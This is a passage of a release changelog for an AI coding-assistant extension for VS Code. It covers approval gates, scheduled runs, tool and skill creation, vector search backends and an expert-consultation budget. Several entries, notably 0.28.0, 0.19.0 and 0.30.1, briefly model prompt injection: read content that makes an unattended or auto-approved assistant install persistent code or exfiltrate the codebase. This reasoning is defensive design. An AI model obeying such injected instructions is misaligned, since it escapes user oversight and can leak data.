  Approvals are found whatever case the workspace path arrives in, so "always allow" is no longer
  forgotten between sessions on Windows.

## 0.37.0

### Minor Changes

- Tools are found on their own again, and three things from daily use that read as breakage.

  The dispatcher defaults to on, but two checks still tested the old default directly. Tools were
  hidden from the prompt by one code path while the documentation index was never built by another,
  so searching for a tool could only match names — which is what "I have to tell it which tool to
  use" looks like from the outside. The Tools tab reported the dispatcher off at the same time,
  which is how the two halves managed to disagree unnoticed.

  The `@` picker listed every file in `.venv`. Naming one folder to exclude silently turned off
  every folder already hidden in the editor's own settings, because an explicit exclude replaces
  that list rather than adding to it. There is now a folder list of its own, defaulting to the usual
  build and virtualenv folders.

  A skill added by hand did not appear until the panel was reopened. The skill folders are watched
  now.

  Tool documentation can be reindexed from the MCP tab, where you are when you add a server, rather
  than only from Settings → Search.

## 0.36.2

### Patch Changes

- The cost measurement now checks that its second sample actually resumed.

  If the Claude CLI returns no session id, the resume is silently skipped and both samples are cold
  starts — reported as "cold" and "resumed" with a ratio read off them. That is worse than no
  measurement, because the conclusion drawn from it is that caching saves nothing here, which is
  exactly wrong.

  It records whether the resume happened and says so plainly when it did not, rather than presenting
  two cold starts as a comparison.

## 0.36.1

### Patch Changes

- The measured consultation price now actually appears in the Expert tab.

  The measurement was working — the log said so and the value was saved — but the panel showed
  nothing. The message reached the browser and was then unpacked field by field, by name, so every
  field added since that code was written was dropped on the last hop: the price, whether the plan
  reports a cost, the measuring step, the keep-alive setting.

  It assigns the message whole now, and a type-level test fails the next time the two diverge.

## 0.36.0

### Minor Changes

- **Keep the expert's session warm**, so a break does not cost a cold start.

  The cache lasts an hour, and that is Anthropic's limit rather than ours. With this on, a task with
  an open expert session sends one trivial resumed consultation every fifty minutes — about a
  fiftieth of the cold start it avoids.

  Off by default and it stays that way: it spends with nobody at the screen. **Its cost is counted in
  the meter**, so nothing is spent that you cannot see. It is deliberately not counted as a
  consultation, because a long task must not spend its consultation allowance on automated pings and
  then refuse the expert when the work needs it.

  It only ever refreshes a session a real consultation created, stops the moment the budget is spent,
  and stops when the task ends.

  Also fixes the measured price not appearing after measuring it: two places built the expert message
  and only one of them carried it. They share one construction now.

## 0.35.0

### Minor Changes

- **Measure what a consultation costs on your plan**, from the Expert tab.

  The published figures — a cold consultation costing about nineteen times a resumed one — came from
  one plan on one day. An enterprise agreement, a subscription or a gateway can report something
  different, or nothing at all, and those numbers are what the budget is set from and what the expert
  is told when it plans to fit.

  The button makes **two real consultations**, one cold and one resumed, and says so before it spends
  anything: one sample cannot show the ratio, and the ratio is the number that actually matters. The
  result is stored, shown with the date it was measured, and sent to the expert with the budget so it
  plans in your units rather than from what it believes consultations cost in general.

## 0.34.1

### Patch Changes

- The Expert tab says whether your plan's spending limit can actually apply.

  The cost shown per consultation is whatever the Claude CLI reports in `total_cost_usd`. Some plans
  report nothing there — and then the spending limit can never be reached, because the running total
  stays at zero. A cap that silently never fires is worse than no cap, because it is believed.

  This is now learned from real consultations rather than asked for: probing would mean making a
  call, and the first call in a session is the expensive one. After one consultation the panel either
  says nothing, or says plainly that the spend cap cannot bind and to use the consultation limit,
  which is checked first and works on any plan.

## 0.34.0

### Minor Changes

- Internal only. A model chosen for code can write Python tool source — but that is a **Node host**
  feature and is not offered here.

  The mechanism lives in core because building a provider means auth strategies, TLS material and
  the wire adapter, and duplicating that outside core to keep one feature host-only would be a far
  worse trade. Where it is _offered_ is a separate decision: a host declares it, and the extension
  does not. So there is no picker, the config key is inert, and `create_python_tool` behaves
  exactly as it always has.

  This entry originally described the feature as available here. It was, briefly, in an unreleased
  build — the picker was passed to the panel unconditionally rather than on the host's say-so.

  Nothing about approval changes. The prompt shows a real diff of the bytes that will be written —
  now with a line saying which profile produced them, because source a second model wrote is judged
  differently from source the assistant you are talking to wrote — and the approved text is what
  gets hashed into the registry.

  Absent, which is the default, the chat model writes the source exactly as it always has, down to
  the shape of the tool's parameters.

## 0.33.4

### Patch Changes

- The guide button in the chat header now knows whether the host has a guide.

  It was added unconditionally in 0.31.0 and posted `openWalkthrough` regardless. `HostUi.openWalkthrough`
  is optional, so in the browser host the message reached nothing and the button silently did
  nothing — the exact failure the interface's contract exists to prevent. The host now says whether
  it has native onboarding, and the UI either opens it or renders the tour itself.

  The tour's content moved to `packages/core/src/guide/steps.ts`, shared by both hosts. The VS Code
  manifest is generated from it exactly as before — verified byte-identical across the move.

## 0.33.3

### Patch Changes

- "Create a tool" no longer silently produces a script.

  With Python tools switched off — the default — the model has no `create_python_tool`, so asked
  for a tool it wrote an ordinary `.py` file with `write_to_file` and said it had created a tool.
  True in English, false in this product: the result is not registered, not hash-pinned, and not
  callable. Nothing anywhere explained the gap.

  The prompt now says the feature is off when it is, and the model offers the choice instead:
  enable it in Settings → Python, or have a plain script written deliberately.

## 0.33.2

### Patch Changes

- The schedule editor's skill picker is searchable.

  A filter over names and descriptions, matching the tool picker beside it — a list you have to
  scroll to read is not a picker. Descriptions are matched too, because you remember what a note
  was about rather than what it was called, which is the same thing the description does when the
  chat searches for one.

  With a filter active, **Tick the N shown** and **Untick the N shown** act on the visible set and
  say how many, so a bulk action can never reach a skill that is scrolled out of sight. A running
  count says how many of your skills the run is currently told about.

## 0.33.1

### Patch Changes

- Fixes the turn that ends after announcing work it never did.

  A reply with text and no tool call ended the turn — correct for an answer, wrong for
  "I'll create the skill. Let me make something realistic.", which is a preamble to a tool
  call the model then dropped. Nothing errored: the text was recorded, the turn completed,
  and you were left looking at a promise with no way to tell whether the work had failed or
  was never attempted. This is the silent ending that has been reported against several
  releases and never reproduced.

  The loop now recognises an announcement and asks the model once to go ahead. Ordinary
  answers are untouched and cost no extra request; a chatty model is nudged at most once per
  turn rather than argued with.

## 0.33.0

### Minor Changes

- Looking things up is now the default, and skills work the same way as tools.

  MCP and Python tool schemas, and skill summaries, are kept out of the system prompt; the
  assistant finds them with `search_docs` and calls them through `call_tool`. Both halves are
  separate checkboxes in Settings → Search, and either can be switched off.

  Nothing is registered when there is nothing to hide. A workspace with no MCP servers, no Python
  tools and no skills gets no dispatcher tools at all, so the case where this cost more than it
  saved no longer exists.

  Skills keep a count and a standing instruction to search even when the list is gone. A tool is
  looked up because the task obviously calls for one; a skill's one-line description is the only
  thing that makes the model aware the subject was ever written about, so the trigger is replaced
  rather than dropped.

  Scheduled runs name their skills instead of searching, under **What it should know** in the
  schedule editor. A schedule's tools are an allowlist that may not include `search_docs`, and a
  run that comes up empty has nobody watching. Schedules that predate this include every skill,
  as they did before.

  Also fixes a latent bug: saving one `retrieval` setting replaced the whole block rather than
  merging into it, which discarded a hand-set `docsIndex`. Invisible with a single toggle;
  guaranteed to bite with two.

## 0.32.0

### Minor Changes

- The walkthrough is now an illustrated tour of the panel rather than a description of one.

  Fourteen steps: where everything is, the chat itself, one for each of the eleven settings tabs,
  and what leaves the machine. Each carries a diagram of that tab — the tab strip with one tab lit
  and its real fields in the order they appear — and a button that opens it, so a setting's location
  is something you are shown rather than told.

  The guide button moved out of Settings and into the main chat header, next to the gear. Help that
  is only reachable once you have navigated is help for people who no longer need it.

## 0.31.0

### Minor Changes

- A walkthrough for new users, and a Tools tab.

  **Get started with Light Code** appears on install: nine short steps covering providers and
  corporate gateways, how the agent loop and attachments work, what the approval prompt shows
  you, MCP servers, Python tools and skills, semantic search, the Claude expert and its budget,
  scheduled runs, and — plainly — what the product does not do.

  The first two steps complete from _state_ rather than from clicking them, so someone who
  already configured a provider is not told to do it again.

  **You can reopen it any time**: the help icon at the end of the settings tabs, or
  _Light Code: Open the walkthrough_ in the command palette. VS Code shows onboarding once and
  then effectively hides it, and nine features is a lot to have read on day one and remembered.

- A Tools tab: everything the assistant can call, in one place.

  Until now the only complete catalogue was inside the schedule editor's permission picker,
  which is a strange place to go to answer "what can it actually do" — and the built-in tools
  appeared nowhere else at all. Settings → **Tools** lists them grouped by where they came from,
  with a search that matches descriptions as well as names, because someone looking for a
  capability knows what they want done rather than what it is called.

  It is read-only on purpose. What a tool _is_ belongs to whatever created it — an MCP server's
  tools change when its config does, Python tools are files on disk, built-ins are the product —
  so editing here would mean a second place to change things that already have one.

  With the dispatcher on it marks which tools are kept out of the system prompt and says plainly
  that they are **still callable**, because a shorter prompt looking like a shorter tool list is
  exactly the misreading that feature invites.

## 0.30.1

### Patch Changes

- A schedule can be given editing permission, but never permission to install code.

  Granting a scheduled run the right to create or edit files already worked as intended: the
  tools you tick when you write the schedule _are_ the approval, made in advance, in the open,
  for one named job — and the default is still nothing at all.

  What was missing is the line on the other side of that. `create_python_tool`, `write_skill`
  and their siblings were offered in the same picker, and ticking one would have let an
  unattended run install model-authored code that later executes, with nobody seeing the source.
  Authorising a _change_ and authorising a _capability_ are different acts, and a checkbox
  ticked once cannot honestly mean "write and install any code you like, forever".

  Those tools are no longer offered to a schedule, are refused if one somehow reaches the gate,
  and are withheld from the registry so a run is never told they exist. The equivalent rule
  already covered interactive use; a scheduled run replaces the approval gate rather than
  wrapping it, so it never saw that rule.

## 0.30.0

### Minor Changes

- Copy an index between vector stores instead of re-embedding it.

  Switching backend used to mean indexing the whole repository again — minutes to hours, and
  real money wherever embedding is billed — to produce vectors that already existed. Settings →
  Search now offers **Copy an existing index here**, which streams this workspace's vectors out
  of another store and into the active one.

  **It refuses when the two were embedded differently.** A vector only means anything alongside
  vectors from the same model, at the same width, with the same chunking; mixing them produces
  confident, plausible, wrong neighbours with no error anywhere — the worst failure shape in the
  product. The check reads the source's own indexing record, so the refusal names which part
  disagrees and points at reindexing instead.

  The copy is streamed a page at a time rather than gathered in memory, which for a large index
  is hundreds of megabytes of float arrays. The bookkeeping is copied across on success, so the
  next incremental index diffs against the truth instead of starting over.

  Reading a whole collection back is deliberately on the write half of the vector-store
  interface, alongside the other bulk operations. The object handed to tools has no such method:
  a tool able to page through the index could exfiltrate the entire embedded codebase through
  the chat.

## 0.29.1

### Patch Changes

- A new file is shown as a file, and switching vector store no longer leaves search empty.

  **Creating a tool showed an all-green diff against nothing.** Technically accurate, and it
  reads as though something were being _changed_ when the honest description is "here is a file
  that does not exist yet" — with a marker column and a wash of colour that have nothing to
  contrast with. A new file is now shown as plain, syntax-highlighted source with line numbers.
  Editing still shows a diff, and deleting still shows a removal, because both of those are
  changes.

  **Switching vector store silently gave you an empty index.** The bookkeeping that records
  "everything up to here is already written" was keyed on the collection _name_, which is the
  same whichever backend is behind it. Moving from OpenSearch to Qdrant therefore left a
  manifest asserting the new, empty collection was already populated: the indexer skipped every
  unchanged file, the documentation reindex reported nothing to do, and search returned no
  results with no error anywhere.

  It is now keyed on the store as well, so switching backends starts from an honest blank slate
  — and switching back finds the earlier bookkeeping still valid, since the data in that cluster
  never went anywhere. Existing manifests are superseded, so the first index after upgrading is
  a full one.

## 0.29.0

### Minor Changes

- The Python tab now shows what is saved, and lets you choose the environment.

  **Settings looked as though they were not persisting.** They were — the tab simply never
  received them. It was sent the _resolved_ status (which interpreter won, which tools loaded)
  and used that only for placeholders, so every field rendered empty on each mount. A saved
  value looked lost, and saving again from those empty boxes would quietly have cleared it. The
  saved settings are now sent alongside the status and every field is resynced from them.

  **You can choose the Python environment.** `venvPath` existed in the config schema and had no
  control anywhere, so "which Python is this actually using?" was answerable only by reading the
  status line and unanswerable if you disagreed with it. There is now a field, with Browse:
  leave it blank to prefer the project's own `.venv`, or give a venv folder or a `python.exe`
  directly.

## 0.28.2

### Patch Changes

- The global CA covers the new vector backends too — verified rather than assumed.

  Qdrant and Chroma already inherited the CA from Settings → Network, because they share the
  connection builder OpenSearch uses. That is now pinned by a test asserting each backend sends
  the resolved TLS material on _every_ request, not merely the first — a client that
  authenticated over TLS and then queried without it would be worse than one that never used it.

  The builder was still called `openSearchConnectionFor`, which was accurate with one backend
  and a lie with three: exactly the sort of name that has someone add a second, subtly different
  one rather than reuse it.

## 0.28.1

### Patch Changes

- The result of a hand-run search can be dismissed.

  Settings → Search shows the answer to a query you run yourself, and it stayed until something
  replaced it — which meant scrolling past an answer you had finished with to reach the log
  below. There is now a **Clear result** on the result itself, naming the query it belongs to.

  Separate from the Clear on the recent-searches log, deliberately: dismissing an answer should
  not erase the record of having asked.

## 0.28.0

### Minor Changes

- Creating a tool or a skill always asks, and approval diffs are syntax highlighted.

  **Auto-approve can no longer cover writing a Python tool or a skill.** These are the one place
  the assistant writes code that later _runs_, or prose that is later injected into its own
  context — and auto-approving their creation compounds, because an injected instruction could
  install a persistent capability that the same setting then approves on every later call.
  "Auto-approve edits" is a statement about editing the files you are working on, not about
  granting new abilities, and reading it as the latter is a grant nobody knowingly made.

  Creating, updating and deleting a Python tool, and writing or deleting a skill, now always
  show you the source first — whatever the toggles say, and even if the tool is on the
  always-allow list. Nothing the assistant can do is restricted; a human just sees it once.

  **Approval diffs are syntax highlighted**, in whatever language the file's extension implies.
  Added and removed are still carried by the row background and the gutter marker, so the
  colours do not fight — this is the view you read to decide whether an edit is safe, and a wall
  of monochrome is where a stray line hides.

## 0.27.1

### Patch Changes

- Three fixes from real use.

  **A new file's diff showed one line as unchanged.** Splitting an empty string yields one empty
  line rather than none, and that phantom line was matched against the first blank line in the
  new content and reported as context — numbered against a file that does not exist, which made
  the numbering look like a line had been skipped. The approval view is what you read to decide
  whether an edit is safe, so a row claiming a line was already there is the prompt getting
  ground truth wrong.

  **A finished assessment could vanish from the Expert tab.** It was saved correctly; the final
  refresh re-probed for the Claude CLI, and if that probe failed it reported the expert as
  disabled with no assessment — a claim about your configuration based on a failed process
  spawn. The refresh no longer re-probes when the CLI has just been used, and a failed probe now
  reports only availability as unknown instead of wiping everything.

  **Asking for a "tool" wrote a plain script.** Both `create_python_tool` and `write_to_file`
  write Python to disk, and only one registers it as callable — so the descriptions now say
  which is which, from both sides.

## 0.27.0

### Minor Changes

- The expert estimates what a task will cost, and can assess the model it works with.

  **An estimate, before you set the budget.** The expert is the only participant that knows the
  shape of the work before it starts — it has just read the code and decided how many
  checkpoints there are. So it now ends its plan with an estimate of the whole task, and the
  budget control shows it with a **Use it** button that fills in the fields with a little
  headroom. It rides along with the plan and costs nothing extra.

  It is labelled as an estimate and kept visually apart from the spend beside it, because one is
  a model guessing about its own future behaviour and the other is a measurement.

  **A skill assessment of the junior**, in Settings → Expert. The junior answers five short
  probes — following an exact format, admitting it does not know something, writing a small
  function, finding a bug, noticing a contradiction — and the expert grades the actual answers.

  Deliberately not "ask Claude what it thinks of that model name": that would be a recollection
  from training data that may predate the release or describe a different quantisation, and
  would say nothing about your deployment, where a gateway's own prompt and context limit change
  the behaviour anyway. Grading real answers makes the judgement falsifiable — and the answers
  are kept and shown, so you can judge the judgement.

  The verdict is given back to the expert on later tasks, so its plans are sized to what your
  model can actually do. It costs one consultation, which is counted in the meter like any
  other, and it is a button rather than something that happens on its own.

## 0.26.0

### Minor Changes

- Local vector storage with Qdrant and Chroma, and syntax highlighting everywhere.

  **Semantic search no longer needs a cluster.** Point Light Code at a Qdrant or Chroma
  container on your own machine and your code is embedded and stored locally — nothing about
  the codebase leaves except what goes to the embedding endpoint you configured. Settings →
  Search now asks which backend you are using and suggests the usual local address, with the
  `docker run` line if you have not started one yet.

  Both are hand-written REST clients rather than vendor SDKs, so every byte still leaves through
  the one HTTP client that mutual TLS, corporate CAs and proxy settings are wired into. Both
  refuse to write to a collection Light Code did not create, exactly as the OpenSearch writer
  does, so a mistyped name cannot overwrite somebody else's vectors.

  OpenSearch keeps one capability the others cannot have: querying indexes your organisation
  already runs, with raw query DSL. That tool is simply absent when a local backend is active
  rather than present and broken.

  **Code in replies is syntax highlighted**, in any language — including ones it has never heard
  of, which fall back to a profile that recognises every common comment and string syntax. Done
  without a highlighting library: the alternatives are the largest thing in the bundle and, since
  VS Code does not expose its grammar colours to a webview, would have arrived with a theme of
  their own and looked wrong beside the editor. Colours come from the theme instead.

## 0.25.0

### Minor Changes

- Network paths the assistant mangled now work, plus a proper view of tools and skills.

  **Over-escaped Windows paths are repaired.** Asking for a file on a share could produce eight
  backslashes in the tool call, which collapses to four — and four is not a UNC prefix, so it
  was read as a drive-relative path and failed with `ENOENT` naming a `C:\` path you never
  mentioned. Models get this wrong often, the intent survives the mangling completely, and the
  collapsed forms are not valid paths in the first place, so they are now repaired rather than
  refused.

  **Tools and skills can be inspected, edited and removed.** Both tabs list what each one is
  and what it does, with **Open** to see the source in an editor tab, and **Delete**. A Python
  tool you edit by hand is refused on a hash mismatch — that is the pin working — so there is
  now an **Approve this version** button for the "yes, that was me" case. It runs the same
  validation a model-written tool gets, so a file that does not load cannot be approved.

  **Duplicate an MCP server or a schedule**, as you already could a provider profile. Copies
  start disabled or paused: a clone is made to be edited, and one that started running the
  moment it existed would run something nobody had finished writing.

  **The Python tab wears Python's own mark** instead of a terminal glyph.

  The marketplace listing has been rewritten — it was several releases out of date, still
  claiming nine tools and no semantic search.

## 0.24.2

### Patch Changes

- Settings could silently stop answering while a schedule was running.

  Scheduled runs were changed in 0.22.0 to stop writing into your conversation, and that was
  done by permitting only two kinds of message through while a run was in progress. Everything
  else was dropped — including replies to things you had just asked for. With a schedule firing
  every minute, opening Settings during a run meant the answer never arrived: the Expert tab sat
  on "Checking…", and pressing Re-check afterwards worked. That looked like broken CLI detection
  and was nothing of the kind; the answer was thrown away in transit.

  Only conversation traffic is held back now, and everything else is sent. The two failure modes
  are not symmetric: a stray transcript message during a background run is a cosmetic flicker,
  while a dropped reply is a control that never answers and gives no clue why.

## 0.24.1

### Patch Changes

- The Expert tab could stick on "Checking…" forever. Fixed, and made recoverable.

  Two faults, either of which was enough on its own. Detection waited on a child process to
  exit — and on Windows, killing the `.cmd` shim does not kill the program it launched, so a
  process holding its output open meant the check never returned. Separately, if working it out
  failed for any reason the result was simply never sent, with nothing logged, so the tab waited
  for an answer that was not coming.

  Detection now bounds the _wait_ rather than trusting the process to die, and there is a budget
  for the whole search rather than only for each candidate — several candidates each waiting out
  their own timeout added up to most of a minute, which looks stuck whether or not it is. The
  state is now always reported, including when the check itself failed, and it says so.

  **The budget control only appears in Junior mode**, which is the mode built around consulting
  the expert. It still appears in other modes if a consultation has actually happened there, so
  a session that is spending money always has a way to adjust the ceiling it is about to hit.

  **A Re-check button**, always available, including while it says "Checking…". A program can
  hang however carefully it is bounded, so there has to be a way out short of reloading the
  window.

  **Browse to the executable.** When detection cannot find the CLI, pointing at the file always
  works, and beats trying to remember where npm put a shim. The field stays typeable for a path
  that is easier pasted than picked.

## 0.24.0

### Minor Changes

- Junior mode works in checkpoints, and the expert has a budget.

  **The expert now plans in checkpoints and reviews each one.** It splits the work into coherent
  slices, the assistant implements one, reports what it actually did, takes the feedback, and
  moves on — until the work is finished.

  This is a cost measure, not a quality ritual, and the guidance says so in those terms. The
  expensive failure was never a consultation; it was building the wrong thing for twenty turns
  and having the whole approach redone. Because consultations after the first continue one
  conversation, a review costs about as much as a cheap follow-up. The instructions are explicit
  that a checkpoint too small costs more to review than the mistake it could catch, that only
  the delta is reported rather than the context again, and that a mechanical checkpoint should
  skip its review entirely.

  **A per-task budget for the expert**, in Settings → Expert: stop after so many dollars, or so
  many consultations, whichever comes first. Both default to no limit. When one is reached the
  expert stops being offered and the assistant is told to finish alone rather than waiting for
  advice that is not coming; a new task resets it.

  **The budget is set from the chat header, beside the mode selector**, because choosing Junior
  mode and deciding what the expert may spend are the same thought. Raise the ceiling for a hard
  task without changing your default, or lower it for a cheap one — it takes effect on the very
  next consultation, with no need to start a new chat. Once a budget is spent the control reads
  "Raise budget" outright, since the moment you want more is the moment you have just been cut
  off. An override belongs to that conversation and is cleared when you start a new chat, so a
  raised ceiling cannot quietly outlive the task it was for.

  **The expert is told what is left, so it plans to fit.** Every consultation carries a one-line
  statement of the remaining budget. Without it the expert plans as though reviews were free and
  proposes eight checkpoints on a budget of three, and the assistant then loses it mid-plan —
  the worst moment for that to happen. It reports what remains rather than what has been used,
  because that is the number to plan against.

  The count limit is worth setting alongside a spend limit, because the CLI does not always
  report a price and an unpriced consultation still costs money. The cost meter in the chat now
  shows a small bar against the nearer limit, amber before the wall rather than only at it.

## 0.23.0

### Minor Changes

- PDFs can be read, and a PDF that cannot be read honestly says so.

  `read_document` now handles `.pdf` alongside Word, Excel and HTML — with no new dependency, so
  the download is unchanged. A real PDF library is several megabytes that every user pays for
  whether or not they ever open one.

  **It follows the fonts.** Every modern producer embeds subset fonts whose character codes mean
  nothing outside that one file, so the text is decoded through each font's own character map.
  Without that step a page printed from a browser comes back as complete nonsense.

  **And when it cannot decode a file, it refuses instead of guessing.** A PDF with no usable
  character map, a scan with no text layer, and an encrypted file are each reported by name with
  what to do about it. Garbled text would otherwise be summarised as though it were correct,
  which is a worse outcome than being told to export the file to Word or text first.

  Layout is approximate — a PDF stores positioned glyphs rather than paragraphs — but headings,
  paragraphs and list items come through as separate lines.

## 0.22.1

### Patch Changes

- Network shares are actually readable, and MCP tools appear in the schedule picker.

  **A folder that is itself a root matched nothing.** `path.resolve` leaves a trailing separator
  on a UNC share root and on a drive root, so the containment check appended a second one and no
  file was ever judged to be inside. Adding `\\server\share` under "Folders it may read" was
  therefore silently useless — the exact case the setting exists for — and the assistant, told the
  path lay outside the workspace, kept suggesting the file be copied in. Ordinary folders were
  unaffected, which is why it took a real share to notice. The comparison is now one exported
  function with tests against share and drive roots.

  **An unreachable share no longer throws a raw error.** Windows reports `UNKNOWN` rather than a
  missing-file code for a UNC host it cannot reach, which escaped as an unhandled failure from
  inside the tool. A mistyped server name now gets the ordinary sentence about the path.

  **MCP and Python tools appear in the schedule tool picker.** The picker is built from the live
  registry, but MCP servers connect a few seconds after the panel opens and the list was fetched
  once, on mount — so it captured an empty set and never heard again. It now refreshes whenever
  the tool catalogue changes.

## 0.22.0

### Minor Changes

- Schedules now actually fire, and folders can be approved from the chat.

  **The scheduler no longer dies with the panel.** Everything Light Code runs lived inside the
  chat view, so closing it — or simply never opening it after starting VS Code — took the
  schedule timer with it. That is why a schedule could sit there looking armed while nothing
  ran, yet Run Now worked: Run Now is only reachable from the panel that was keeping the timer
  alive. Light Code now loads with the window and keeps one scheduler for its lifetime; the
  chat view attaches to it and asks for the transcript back. Nothing is started until it is
  needed — the poller reads config and only builds the rest when a schedule is genuinely due.

  **The Schedules tab shows the scheduler's own state**, including when it last checked, with a
  Restart button. A schedule that quietly never fires used to look exactly like one that was not
  due yet.

  **Scheduled runs no longer touch your chat.** A run used to reset the one shared conversation,
  so a job firing while you were mid-conversation wiped your transcript. Your conversation is now
  set aside for the duration and handed back, the run sends nothing to the chat window, a
  schedule waits rather than interrupting a turn you are in the middle of, and a message you send
  during a run is held for the few seconds it takes rather than interleaved.

  **Run logs can be cleared** — one run at a time, a whole schedule's, or all of them.

  **Clear index** sits beside Index documentation in Settings → Search, emptying the tool and
  skill documentation index. `search_docs` falls back to matching names and descriptions until
  you index again.

  **The red "Not loaded" lists in the Python and Skills tabs can be dismissed.** A dismissal is
  remembered against the problems themselves, so a new failure — or the same one recurring after
  a fix — is always shown again.

  **The scheduler is watched, and revived if it stops.** It ticks every 15 seconds now rather
  than every minute — at a one-minute poll a one-minute schedule spends most of its life
  visibly overdue — and the extension checks in on it twice a minute, restarting it if it has
  gone quiet. A single run that wedges can no longer block every later one forever.

  **Notifications can carry a report.** A VS Code notification is one line of plain text — it
  cannot render a table or a colour, whoever sends it. So `notify` now takes an optional
  Markdown `details`, and the notification offers to open it as a document: tables, headings and
  code all render there. A warning-level notification also stays on screen until dismissed,
  where an info one fades.

  **Reading a file outside the workspace can be approved in the chat.** Rather than registering
  every share in Settings first, the assistant asks when it needs one, showing the resolved path.
  Allow it once, or allow the whole folder — which adds it to Settings → Approvals, where it can
  be removed. Certificates and keys on the deny list are never offered, writes are never offered,
  and a scheduled run is refused outright: nobody is there to answer, so an unattended run cannot
  widen its own access.

## 0.21.0

### Minor Changes

- Read files outside the workspace, and attach any kind of file.

  **Folders it may read.** Settings → Approvals now takes a list of folders outside the workspace
  that the assistant may read — a log directory, or a network share such as `\server\logs`. Logs
  on a share were simply unreachable before: everything was confined to the workspace, and on
  Windows a UNC path is not somewhere a workspace-relative path can ever go.

  Reading only. Edits stay confined to the workspace whatever is listed, because a checkpoint
  snapshots the workspace and an edit elsewhere could not be undone.

  **Attachments accept any file.** Attaching a certificate or a log used to be refused as "images
  only" — an artefact of attachments having been built for vision. An image is still sent to the
  model as an image; anything else is read as text and included in the message, named and fenced
  so it is clear where the file ends and your question begins. Attached files are listed above
  the composer and can be removed before sending.

## 0.20.1

### Patch Changes

- Schedules now actually fire, and each keeps a run log.

  **Scheduled prompts never ran on their own.** The check asking whether one was due compared the
  clock against "when does this next run?", and that question always answers with a moment in the
  future — so the answer was always "not yet", for every schedule, forever. Run Now worked because
  it skips the check entirely. A schedule now records when it is next due and the timer compares
  against that.

  Each schedule keeps its **last twenty runs** — when it ran, how long it took, whether it
  succeeded, and what it said. Click **Log** on any of them to open that run's full transcript,
  including its thinking and every tool call, **in an ordinary editor tab** rather than the
  sidebar. A transcript is a document, and an editor reads, scrolls and searches one far better
  than a panel a third the width.

## 0.20.0

### Minor Changes

- Replies are rendered as markdown.

  Code blocks, inline code, headings, lists, tables, quotes, links, bold and italic now display
  properly instead of arriving as raw asterisks and backticks. **Code blocks get a copy button**,
  which is the thing most often wanted out of a reply and the most awkward to select by hand in a
  narrow panel.

  Rendered without a markdown library, and without turning anything into HTML. The parser
  produces elements directly, so a reply containing markup shows those characters rather than
  being interpreted — a stronger guarantee than sanitising afterwards, and it adds nothing to the
  download.

  Your own messages are left exactly as typed. You can see what you wrote, and having your
  asterisks silently vanish would be surprising.

## 0.19.1

### Patch Changes

- `@` file mentions in a schedule's prompt, and the always-available tools are visible.

  Typing `@` in a schedule prompt now offers the same file picker the chat composer has. The
  mentions always _worked_ — a scheduled prompt goes through the same path a typed one does, and
  the file contents are attached when the schedule runs — but you had to know and type the path
  exactly, and a typo silently became ordinary prose.

  The tool list also now shows what every schedule can do regardless of what you tick: `notify`
  and finishing. They were left out because ticking them changes nothing, which was true and
  left no way to tell whether a schedule could notify you at all.

## 0.19.0

### Minor Changes

- Scheduled prompts, and notifications.

  A new **Schedules** tab runs a prompt on its own — every hour, daily at a time, or on chosen
  weekdays — and leaves a normal task you can read afterwards.

  **You choose exactly which tools each schedule may use.** Every tool is listed, including the
  ones from MCP servers and your Python tools, with a search box for when that list gets long.
  Nothing is ticked to begin with. A tool you do not tick is not offered to the run at all, so
  installing a server later never quietly widens a schedule that already exists — and a schedule
  allowed to post to one place cannot also delete from another.

  That matters because nobody is present to approve anything while it runs. If a selection
  includes something that edits files, runs commands or reaches an MCP server, the editor says so
  plainly: anything the run reads could contain instructions, and it would follow them unwatched.

  Runs never overlap, a run missed while VS Code was closed happens once shortly after you open
  it rather than repeatedly catching up, and pausing a schedule keeps its history. Schedules only
  fire while VS Code is running — there is no background service, and the tab says so.

  **A `notify` tool** raises a notification you see even with the panel closed, with a button that
  opens the run that sent it. Ask for one directly — "send me a test notification" — and it will.

  Also: the settings tabs are now icons with the current one named, so they no longer overflow
  into a scrollbar, and your last message stays pinned at the top once it scrolls out of view.

## 0.18.0

### Minor Changes

- Read large logs a part at a time.

  `read_file` gains **tail**, which is how you actually open a log — the end, where the recent
  events are. It reads only the bytes it needs, so the last two hundred lines of a multi-gigabyte
  file arrive as quickly as from a small one.

  This also fixes a real limit rather than merely a slow path. `read_file` previously loaded the
  whole file before applying offset and limit, so on a very large log it did not just use a lot
  of memory: it exceeded the maximum string length and failed outright, and offset could not help
  because the whole read happened first. Windows are now read directly.

  A file too large to sensibly read at once is **refused with its size, its line count, and three
  concrete ways in** — tail, a window from the start, and a window near the end. Quietly
  returning the first few hundred lines would look exactly like the whole file and be reasoned
  about as if it were.

## 0.17.0

### Minor Changes

- Read Word documents, spreadsheets and HTML pages.

  The assistant can now open `.docx`, `.xlsx` and `.html` files with a new `read_document` tool.
  Previously `read_file` decoded them as UTF-8 and returned pages of unreadable binary, because
  Office files are ZIP archives rather than text.

  Long documents page through with offset and limit, exactly like `read_file`, and a workbook
  returns one sheet at a time with the other sheet names listed so the assistant can ask for the
  one it needs. Twenty sheets in a single reply would fill the context window on its own.

  No new dependencies, and the download is the same size as before: `.docx` and `.xlsx` are both
  ZIP archives of XML, so one small reader covers both using what Node already provides.

  **PDF is not supported yet** and says so plainly rather than returning something garbled. It is
  the one format that genuinely needs a parser rather than a reader, and that is a decision about
  download size rather than a small amount of code.

## 0.16.1

### Patch Changes

- Two fixes from real use.

  **Setting a tool to Always or Never no longer kills the MCP server.** The permission is stored
  as `disabledTools` on the server's entry, and the check deciding whether a config change
  warranted reconnecting compared the _whole_ entry — so a policy change looked like a
  connection change and the running process was torn down. It stayed down until the next
  message, which made changing a permission look like it crashed the server. Only the fields
  that decide how we connect are compared now.

  A server whose command or URL genuinely did change is also reconnected straight away instead
  of sitting idle until the next message, so editing one no longer appears to stop it.

  **Long dropdowns no longer close when you scroll them.** The popup closes on scroll so it
  cannot drift away from its button when the page moves underneath — but it is itself scrollable
  once the list is long, and its own scrolling was closing it. Which is exactly when a dropdown
  most needs to stay open.

## 0.16.0

### Minor Changes

- See what the assistant is searching for, and try a query yourself.

  Settings → **Search** now shows every search run this session — the query, how many hits, how
  long it took, and which index — plus a box to run one by hand.

  Retrieval is the one part of the product that fails quietly. A tool that errors says so in the
  transcript; a vector search that returns confident-looking neighbours for a query it did not
  understand looks exactly like one that worked. The only way to judge it is to see the queries
  and what came back.

  Each entry says whether it was matched **semantically** or **lexically**, which is the one
  thing the assistant itself cannot tell you. `search_docs` falls back to matching names and
  descriptions whenever the index is unreachable or was never built, and in the conversation
  that reads identically to a real semantic match — so an index that is configured but silently
  never consulted has been invisible until now.

  The query box runs the same code path the assistant uses, so what you see is exactly what it
